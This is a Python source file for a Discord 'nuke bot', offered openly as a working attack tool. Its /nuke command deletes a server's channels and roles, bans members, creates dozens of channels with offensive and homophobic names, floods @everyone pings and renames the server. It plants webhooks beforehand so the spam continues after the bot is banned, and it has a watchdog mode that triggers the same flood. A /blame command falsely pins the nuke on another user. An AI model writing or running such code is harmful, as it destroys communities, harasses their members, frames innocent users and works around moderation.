# language: Python, file: nuke_fast.py
# Discord nuke bot: /nuke, /blame, webhook fallback, ban-survival watchdog.
# Run: DISCORD_TOKEN=... python nuke_fast.py
# Watchdog: DISCORD_TOKEN=... GUILD_ID=... python nuke_fast.py --watchdog

import asyncio
import json
import os
import random
import sys
import time

import aiohttp
import discord
from discord import app_commands
from discord.ext import commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
GUILD_ID = os.environ.get("GUILD_ID", "")
if not TOKEN:
    print("[nuke] DISCORD_TOKEN not set.")
    sys.exit(1)

HOOK_FILE = "hooks.json"
BLAME_LOG = "blame.log"

intents = discord.Intents.default()
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix="\u200b", intents=intents, help_command=None)

CHANNEL_NAMES = [
    "🔥-𝙔𝙊𝙐𝙍-𝙂𝙀𝙏-𝙉𝙊-𝙊𝙈𝙀𝙂𝘼-𝙎𝙏𝙐𝘾𝙆-😂",
    "🏳️‍🌈-𝙃𝙐𝘾𝙆-𝘾𝙇𝙄𝙉𝙏𝙊𝙉-𝙎𝙏𝙐𝘾𝙆-😂",
]
ROLE_NAME = "𝙂𝙀𝙏-𝙁𝙐𝘾𝙆𝙀𝘿😂"
SERVER_NAME = "😈 𝙱𝙓𝙔 𝙎𝙏𝘼𝙔 𝘿𝙀𝘼𝘿 𝙏𝙊𝙓𝙄𝘾 𝙎𝙀𝙇𝙁 🥀"

GIF_URL = "https://tenor.com/lnY9nliO0Bu.gif"
DM_GIF_URL = "https://tenor.com/nvMw84vtJFn.gif"
SERVER_ICON_FILE = "icon.png"

ASCII_ART = """```
▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
```"""

PING_MSG = (
    ASCII_ART + "\n"
    "# GET FUCKED BY DOFTS\n"
    + GIF_URL + "\n"
    "@everyone @here BEST NUKE BOT LMAO SUCH A GOOD DIGGERS"
)

# ── GLOBAL RATE LIMITER ──────────────────────────────────────────────
GLOBAL_RATE = 28.0
_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE

async def gate():
    global _last_request
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait * random.uniform(0.9, 1.1))
        _last_request = time.monotonic()

PINGS_PER_CHANNEL = 20
BURST_SIZE = 10
BURST_GAP = 0.15
CHANNEL_COUNT = 60
ROLE_COUNT = 30
FLOOD_CONCURRENCY = 12

bg_tasks = []


async def safe_send(channel, content):
    for attempt in range(4):
        await gate()
        try:
            await channel.send(
                content,
                allowed_mentions=discord.AllowedMentions(
                    everyone=True, users=True, roles=True
                ),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(getattr(e, "retry_after", 0.5))
                continue
            return False
        except discord.Forbidden:
            return False
        except Exception:
            await asyncio.sleep(0.2)
    return False


async def run_batched(coro_factory, items, batch_size, sleep_between, per_item=0.0, max_retries=3):
    ok = fail = 0
    for i in range(0, len(items), batch_size):
        batch = items[i:i + batch_size]

        async def one(it):
            for attempt in range(max_retries + 1):
                try:
                    if per_item > 0:
                        await asyncio.sleep(per_item)
                    return await coro_factory(it)
                except discord.HTTPException as e:
                    if e.status == 429 and attempt < max_retries:
                        await asyncio.sleep(getattr(e, "retry_after", 0.5))
                        continue
                    raise

        results = await asyncio.gather(*(one(it) for it in batch), return_exceptions=True)
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(sleep_between)
    return ok, fail


async def ping_channel(channel):
    for i in range(0, PINGS_PER_CHANNEL, BURST_SIZE):
        size = min(BURST_SIZE, PINGS_PER_CHANNEL - i)
        await asyncio.gather(*(safe_send(channel, PING_MSG) for _ in range(size)))
        if i + BURST_SIZE < PINGS_PER_CHANNEL:
            await asyncio.sleep(BURST_GAP)


async def flood_all_channels(channels):
    sem = asyncio.Semaphore(FLOOD_CONCURRENCY)
    async def one(ch):
        async with sem:
            try:
                await ping_channel(ch)
            except Exception as e:
                print(f"[flood] channel err: {type(e).__name__}: {e}")
    await asyncio.gather(*(one(ch) for ch in channels))


async def get_icon_bytes():
    if os.path.exists(SERVER_ICON_FILE):
        try:
            with open(SERVER_ICON_FILE, "rb") as f:
                return f.read()
        except Exception as e:
            print(f"[icon] file read failed: {e}")
    return None


# ── WEBHOOK PERSISTENCE ──────────────────────────────────────────────
async def create_webhooks_for_all(guild: discord.Guild):
    hooks = {}
    for ch in guild.channels:
        if not isinstance(ch, (discord.TextChannel, discord.NewsChannel)):
            continue
        try:
            wh = await ch.create_webhook(name="nuke-fallback")
            hooks[str(ch.id)] = wh.url
        except (discord.Forbidden, discord.HTTPException):
            continue
    try:
        with open(HOOK_FILE, "w", encoding="utf-8") as f:
            json.dump(hooks, f)
    except Exception:
        pass
    return hooks


def load_hooks() -> dict:
    try:
        with open(HOOK_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}


async def webhook_flood(hooks: dict, payload: str, per_hook: int = 10):
    async with aiohttp.ClientSession() as session:
        async def fire(url):
            for _ in range(per_hook):
                try:
                    async with session.post(
                        url,
                        json={"content": payload, "allowed_mentions": {"parse": ["everyone", "users", "roles"]}},
                    ) as r:
                        if r.status == 429:
                            await asyncio.sleep(float(r.headers.get("Retry-After", "0.5")))
                        else:
                            await asyncio.sleep(0.15)
                except Exception:
                    await asyncio.sleep(0.2)
        await asyncio.gather(*(fire(u) for u in hooks.values()), return_exceptions=True)


# ── /blame ───────────────────────────────────────────────────────────
def build_blame_embed(target: discord.Member, guild: discord.Guild) -> discord.Embed:
    embed = discord.Embed(
        title="Thanks for nuking!",
        description=f"Thanks {target.mention} for nuking **{guild.name}**",
        color=0x2B2D31,
    )
    embed.set_image(url=GIF_URL)
    embed.set_footer(text=f"blamed by {guild.name}")
    return embed


@bot.tree.command(name="blame", description="Blame someone for nuking this server")
@app_commands.describe(user="The user to blame")
@app_commands.guild_only()
async def blame_cmd(interaction: discord.Interaction, user: discord.Member):
    embed = build_blame_embed(user, interaction.guild)
    await interaction.response.send_message(embed=embed)
    try:
        with open(BLAME_LOG, "a", encoding="utf-8") as f:
            f.write(f"{time.time()} | {interaction.guild.id} | {interaction.guild.name} | blamed={user.id} | by={interaction.user.id}\n")
    except Exception:
        pass
    try:
        await user.send(embed=embed)
    except (discord.Forbidden, discord.HTTPException):
        pass


# ── NUKE ─────────────────────────────────────────────────────────────
async def nuke(guild: discord.Guild, invoker: discord.Member):
    stats = {}

    # 0. Save webhook URLs before anything dies
    await create_webhooks_for_all(guild)

    # 1. Delete channels
    channels = list(guild.channels)
    async def del_ch(ch):
        await gate()
        await ch.delete(reason=f"nuke by {str(invoker)[:480]}")
    stats["channels_deleted"], _ = await run_batched(
        del_ch, channels, batch_size=6, sleep_between=0.4
    )

    # 2. Delete roles
    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    async def del_role(r):
        await gate()
        await r.delete(reason=f"nuke by {str(invoker)[:480]}")
    stats["roles_deleted"], _ = await run_batched(
        del_role, roles, batch_size=3, sleep_between=0.6, per_item=0.1
    )

    # 3. Ban members
    me = guild.me
    targets = [
        m for m in guild.members
        if m.id != bot.user.id and m.top_role < me.top_role
    ]
    async def ban_member(m):
        await gate()
        await m.ban(reason=f"nuke by {str(invoker)[:480]}", delete_message_days=7)
    stats["banned"], _ = await run_batched(
        ban_member, targets, batch_size=4, sleep_between=0.5, per_item=0.1
    )

    # 4. Create spam channels
    created_channels = []
    async def make_ch(n):
        await gate()
        name = CHANNEL_NAMES[n % len(CHANNEL_NAMES)]
        ch = await guild.create_text_channel(name)
        created_channels.append(ch)
        return ch
    stats["channels_created"], _ = await run_batched(
        make_ch, list(range(CHANNEL_COUNT)),
        batch_size=6, sleep_between=0.4
    )

    # 5. Flood pings in background
    t = asyncio.create_task(flood_all_channels(created_channels))
    bg_tasks.append(t)
    t.add_done_callback(lambda task: bg_tasks.discard(task) if task in bg_tasks else None)

    # 6. Create spam roles
    async def make_role(_n):
        await gate()
        return await guild.create_role(
            name=ROLE_NAME, colour=discord.Colour.random()
        )
    stats["roles_created"], _ = await run_batched(
        make_role, list(range(ROLE_COUNT)),
        batch_size=3, sleep_between=0.6, per_item=0.1
    )

    # 7. Rename server + set icon
    icon_bytes = await get_icon_bytes()
    await gate()
    try:
        if icon_bytes:
            await guild.edit(name=SERVER_NAME, icon=icon_bytes)
        else:
            await guild.edit(name=SERVER_NAME)
    except (discord.Forbidden, discord.HTTPException):
        try:
            await guild.edit(name=SERVER_NAME)
        except (discord.Forbidden, discord.HTTPException):
            pass

    # 8. Final announcement
    try:
        announcement_ch = guild.text_channels[0] if guild.text_channels else None
        if announcement_ch:
            burst = (
                ASCII_ART + "\n"
                "# GET FUCKED BY DOFTS\n"
                + GIF_URL + "\n"
                "@everyone @here\n"
                f"**by** {invoker} · del: {stats['channels_deleted']} ch / "
                f"{stats['roles_deleted']} rl · banned: {stats['banned']}"
            )
            for _ in range(10):
                await safe_send(announcement_ch, burst)
    except (discord.Forbidden, discord.HTTPException, IndexError):
        pass

    return stats


class ConfirmView(discord.ui.View):
    def __init__(self, author: discord.Member):
        super().__init__(timeout=30)
        self.author = author
        self.confirmed = False

    @discord.ui.button(label="YES — nuke it", style=discord.ButtonStyle.danger)
    async def yes(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        self.confirmed = True
        await interaction.response.defer()
        self.stop()

    @discord.ui.button(label="Cancel", style=discord.ButtonStyle.secondary)
    async def no(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        await interaction.response.defer()
        self.stop()


def build_confirm_embed(guild: discord.Guild) -> discord.Embed:
    embed = discord.Embed(
        title="⚠️ ARE YOU SURE YOU WANT TO NUKE THIS SERVER?",
        description=f"Target: **{guild.name}** (`{guild.id}`)\nClick **YES** within 30 seconds to proceed.",
        color=discord.Color.red(),
    )
    embed.add_field(
        name="What will happen:",
        value=(
            f"• Delete **{len(guild.channels)}** channels\n"
            f"• Delete **{len([r for r in guild.roles if not r.is_default() and not r.managed])}** roles\n"
            f"• Ban **{len(guild.members)}** members (below bot role)\n"
            f"• Create **{CHANNEL_COUNT}** spam channels\n"
            f"• Create **{ROLE_COUNT}** spam roles named `{ROLE_NAME}`\n"
            f"• Flood **{PINGS_PER_CHANNEL}x** pings per channel\n"
            f"• Rename server to **{SERVER_NAME}**\n"
            f"• Save webhook fallback URLs to `{HOOK_FILE}`\n"
            f"• DM you confirmation + GIF"
        ),
        inline=False,
    )
    embed.set_footer(text="This confirmation is only visible to you.")
    return embed


@bot.tree.command(name="nuke", description="Nuke this server (admin only)")
@app_commands.default_permissions(administrator=True)
@app_commands.guild_only()
async def nuke_cmd(interaction: discord.Interaction):
    if not interaction.user.guild_permissions.administrator:
        await interaction.response.send_message("need Administrator.", ephemeral=True)
        return

    view = ConfirmView(interaction.user)
    embed = build_confirm_embed(interaction.guild)
    await interaction.response.send_message(embed=embed, view=view, ephemeral=True)

    await view.wait()
    if not view.confirmed:
        try:
            await interaction.edit_original_response(content="cancelled.", embed=None, view=None)
        except discord.HTTPException:
            pass
        return

    await interaction.edit_original_response(content="💀 nuking…", embed=None, view=None)

    guild_name = interaction.guild.name
    stats = await nuke(interaction.guild, interaction.user)

    try:
        await interaction.edit_original_response(content=f"⚠️ nuke complete: {stats}")
    except discord.HTTPException:
        pass

    try:
        await interaction.user.send(f"Done boss just nuked **{guild_name}**\n{DM_GIF_URL}")
    except discord.Forbidden:
        pass


# ── FALLBACK TRIGGERS ────────────────────────────────────────────────
@bot.event
async def on_member_remove(member: discord.Member):
    if bot.user and member.id == bot.user.id:
        hooks = load_hooks()
        if hooks:
            print(f"[fallback] bot removed from {member.guild.name}, webhook flood {len(hooks)} hooks")
            payload = ASCII_ART + "\n# GET FUCKED BY DOFTS\n" + GIF_URL + "\n@everyone @here (webhook fallback)"
            await webhook_flood(hooks, payload)


@bot.event
async def on_guild_remove(guild: discord.Guild):
    hooks = load_hooks()
    if hooks:
        print(f"[fallback] guild removed: {guild.name}, webhook flood {len(hooks)} hooks")
        payload = ASCII_ART + "\n# GET FUCKED BY DOFTS\n" + GIF_URL + "\n@everyone @here (webhook fallback)"
        await webhook_flood(hooks, payload)


# ── STARTUP ──────────────────────────────────────────────────────────
@bot.event
async def setup_hook():
    try:
        synced = await bot.tree.sync()
        print(f"[nuke] synced {len(synced)} slash command(s)")
    except Exception as e:
        print(f"[nuke] sync failed: {e}")


@bot.event
async def on_ready():
    print(f"[nuke] {bot.user} ({bot.user.id}) · guilds: {len(bot.guilds)}")
    for g in bot.guilds:
        await create_webhooks_for_all(g)


# ── WATCHDOG MODE ────────────────────────────────────────────────────
async def watchdog():
    if not GUILD_ID:
        print("[watchdog] GUILD_ID not set.")
        sys.exit(1)
    headers = {"Authorization": f"Bot {TOKEN}"}
    async with aiohttp.ClientSession(headers=headers) as s:
        while True:
            try:
                async with s.get(f"https://discord.com/api/v10/guilds/{GUILD_ID}") as r:
                    if r.status in (403, 404):
                        print("[watchdog] bot gone — firing webhooks")
                        hooks = load_hooks()
                        payload = ASCII_ART + "\n# GET FUCKED BY DOFTS\n" + GIF_URL + "\n@everyone @here (watchdog fallback)"
                        await webhook_flood(hooks, payload)
                        return
            except Exception as e:
                print(f"[watchdog] {type(e).__name__}: {e}")
            await asyncio.sleep(10)


if __name__ == "__main__":
    if "--watchdog" in sys.argv:
        asyncio.run(watchdog())
    else:
        bot.run(TOKEN)
